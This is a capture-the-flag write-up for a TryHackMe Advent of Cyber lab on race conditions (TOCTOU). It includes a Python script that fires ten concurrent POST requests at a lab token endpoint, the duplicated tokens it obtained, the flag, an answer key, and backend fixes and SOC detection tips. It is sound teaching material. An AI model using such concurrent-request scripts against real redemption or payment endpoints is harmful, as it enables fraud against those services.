---
event: TryHackMe Advent of Cyber 2026
day: 12
room: Race Conditions
category: Web
status: done
points:
date: 2026-12-13
tags:
  - ctf/thm-aoc
  - web
  - race-condition
  - toctou
  - python
---

# Day 12 · Race Conditions

> [!info] Challenge
> **TryHackMe Advent of Cyber 2026** · Day 12 · Week 2: Web
> The GET Bandits are working through Wareville's web apps endpoint by endpoint. One system stands out: the **Wareville Incident Review Portal**, where a single report has somehow produced several valid investigation tokens. The rule is one report, one token. The job: find the request that issues the token and prove it can be fired several times at once.
> AttackBox + target VM in split screen. Target: `http://10.48.141.55/`

![Room](images/d12-room.png)

### Learning objectives

- Explain how race conditions happen when concurrent requests read and change the same backend state
- Find the sensitive web request that issues an investigation token
- Use a Python script to hit an endpoint with concurrent requests and confirm the bug

---

## 1 · What is a race condition?

The room's example: McSkidy leaves one Christmas cookie in the SOC Hall. Two elves ask for it at almost the same moment. Each request checks "is the cookie still there?", and because the first claim hasn't been recorded yet, both checks say **yes**. Both elves are told they got the cookie. Only one cookie exists.

![Race condition](images/d12-race-diagram.png)

The portal's backend does the same three steps for every token request:

```text
1. Check whether the report already has an investigation token.
2. Generate the investigation token.
3. Mark the report as processed.
```

Each step is correct on its own. The bug is the **gap between step 1 and step 3**. Any request that arrives during that gap still sees "no token yet" and passes the check.

| Request A | Request B | Report state |
|---|---|---|
| Check: token? **No** | | unprocessed |
| | Check: token? **No** | unprocessed |
| Generate token #1 | | unprocessed |
| | Generate token #2 | unprocessed |
| Mark processed | | processed |
| | Mark processed | processed (2 tokens) |

The formal name is **TOCTOU**: time-of-check to time-of-use. The value you checked is no longer true when you act on it.

> [!note] Not a bypass
> Nothing here skips a security check. Every request passes the real check honestly. The attacker only controls **timing**. That's why the room says the GET Bandits "exploited a timing flaw" instead of breaking a control.

---

## 2 · Exploring the portal

![Portal](images/d12-portal.png)

Report **#12**: "Suspicious login activity detected", source Wareville Town Hall Portal, 12 failed logins, unknown IP, sensitive endpoint `/admin/reports`, 03:14 AM, status **Unprocessed**.

The **AI Incident Reviewer** rates it **High** and recommends "Issue investigation token". It's labelled `assist-only`: it classifies risk, it doesn't enforce anything.

![Token control](images/d12-token-control.png)

**Token Control** states the security rule: one report should only generate one investigation token.

Sequential test, as the task asks:

1. Click **Issue Investigation Token** once → token issued, `Token issued: No` → `Yes`.
2. Click it again → rejected, the report already has a token. Normal, one-at-a-time use is safe.
3. Click **Reset Lab** to put the report back to unprocessed with no tokens.

> [!tip] Why test the normal path first
> If the second click had succeeded, the bug would be broken logic, not a race. Proving the sequential case is safe tells you the check exists and only fails under concurrency.

---

## 3 · Finding the sensitive request

Open DevTools (F12) → **Network**, then click the button. The request that does the work:

```http
POST /api/reports/12/issue-token
```

| Part | Meaning |
|---|---|
| `POST` | Asks the server to perform an action that changes data |
| `/api/reports/12/issue-token` | The token-generation endpoint |
| `12` | The report ID |
| Response | JSON containing the new investigation token |

Before the request: no token. After: exactly one token and status processed. That's the state the race will break.

The `GET` requests to `12` in the Network tab are the page polling the report. They only read data, so they're not interesting. The `POST` is the one that changes state.

---

## 4 · Sending concurrent requests

Clicking fast isn't enough. A human double-click is tens of milliseconds apart, and the server can finish all three steps in that time. A script fires the requests together.

`poc.py` on the AttackBox:

```python
import concurrent.futures
import requests

URL = "http://10.48.141.55/api/reports/12/issue-token"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

| Line | What it does |
|---|---|
| `ThreadPoolExecutor(max_workers=10)` | 10 threads, so 10 requests can be in flight at the same time |
| `executor.map(..., range(10))` | Calls `issue_token()` 10 times, spread across the threads |
| `list(...)` | Waits for all 10 to finish and collects the results |
| `requests.post(URL)` | Sends the token request, same as the button |

```bash
nano poc.py
python3 poc.py
```

![PoC output](images/d12-poc-output.png)

All 10 came back `'status': 'success'`, `'message': 'Investigation token issued.'`, each with a different token: `INV-12-RRAX36`, `INV-12-JIVZWV`, `INV-12-L9308U`, `INV-12-2RFE7Z`, `INV-12-ZXDSMZ`, `INV-12-ZGQZNL`, `INV-12-O08PVH`, `INV-12-RTQX9A`, `INV-12-W3Q5UA`, `INV-12-32P867`.

> [!note] Threads in Python
> Python's GIL stops threads running Python code at the same time, but it's released while a thread waits on the network. Sending HTTP requests is almost all waiting, so threads are fine here.

---

## 5 · Confirming in the portal

Refresh the portal:

![Token history](images/d12-token-history.png)

- **Token History**: 10 tokens for report 12, all issued at **04:04:53**, all from "AI-assisted review"
- Badge: **Duplicate tokens detected**
- Banner: **Race condition confirmed: this report generated multiple investigation tokens.**
- Flag: `THM{one_token_too_many}`

Ten tokens in the same second is the fingerprint. A person clicking a button never produces that.

---

## 6 · What happened?

![What happened](images/d12-what-happened.png)

| | |
|---|---|
| **Expected** | One request generates a token. Every later request is rejected |
| **Actual** | Several requests passed the check before the state was updated, so the backend issued several valid tokens |
| **AI reviewer** | Worked as intended. It recommended a token. It never had the power to issue one |
| **Root cause** | The backend's check-then-update logic isn't atomic |

The diagram's line sums it up: **AI supports decisions, the backend enforces rules.** A recommendation is not an authorisation. Same lesson as Day 9 and Day 11: the server owns the rule.

---

## 7 · How do we fix it?

![Fix](images/d12-fix.png)

| Mitigation | How | Example |
|---|---|---|
| **Atomic operations** | Check and update in one step nothing can interrupt | `UPDATE reports SET processed = 1 WHERE id = 12 AND processed = 0;` then issue a token only if 1 row changed |
| **Database locking** | Only one request can work on report 12 at a time | `SELECT ... FOR UPDATE` inside a transaction |
| **Transactions + uniqueness constraints** | The database itself refuses a second token | `UNIQUE (report_id)` on the tokens table. Request #2's insert fails |
| **Idempotency controls** | Repeating the same logical request returns the same result | Second call returns the existing token instead of minting a new one |

The atomic `UPDATE` works because the database does the "is it still 0?" check and the "set it to 1" in a single operation. Ten requests run it, one changes a row, nine change zero rows and get rejected.

The room's picture: lock the room, check inventory, update inventory, reopen. One claim at a time.

---

## ✅ Answers

![Answers](images/d12-answers.png)

| Question | Answer |
|---|---|
| What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | `Race condition` |
| What makes a race condition possible when several requests reach the same resource before the backend updates its state? | `Timing` |
| How many investigation tokens should one report generate? | `One` |
| What HTTP method is used to issue the token? | `POST` |
| Is the AI classifier the root cause of this vulnerability (yea/nay)? | `Nay` |
| What flag is revealed after you generate multiple investigation tokens for the same report? | `THM{one_token_too_many}` |

---

## 💡 Lessons

> [!tip]- Click to expand
> - A race condition is check → act → update with a gap in the middle. Concurrent requests all pass the check before anyone updates the state (TOCTOU).
> - Test the sequential path first. If one-at-a-time is safe and parallel isn't, it's a race, not broken logic.
> - The target is a state-changing `POST`: redeem, transfer, claim, vote, apply coupon, issue token. Anything meant to happen **once**.
> - Clicking fast won't trigger it. Use a script (`ThreadPoolExecutor`) or tools built for it: Burp Repeater's "send group in parallel" and Turbo Intruder.
> - Real case: in 2015 a researcher moved money between two Starbucks gift cards with parallel requests and ended up with more balance than he started with. Same bug, real money.
> - The fix lives in the backend: atomic updates, locks, unique constraints, idempotency. Not in the UI, not in the AI.
>
> **SOC angle**
> - Burst detection: many requests to the same state-changing endpoint, same source IP or session, within the same second. Ten `POST /api/reports/12/issue-token` at 04:04:53 is the alert.
> - Duplicate records: more than one token, refund, coupon use or payout for the same object ID. Check the timestamps. Identical timestamps point to a race, not a user retrying.
> - Business-logic alerts matter here because there's no malicious payload. The requests look 100% legitimate one by one. Only the count and timing give it away.
> - Response: revoke every duplicate token, keep one (or none, and re-issue), find what each duplicate was used for, then push the atomic fix.
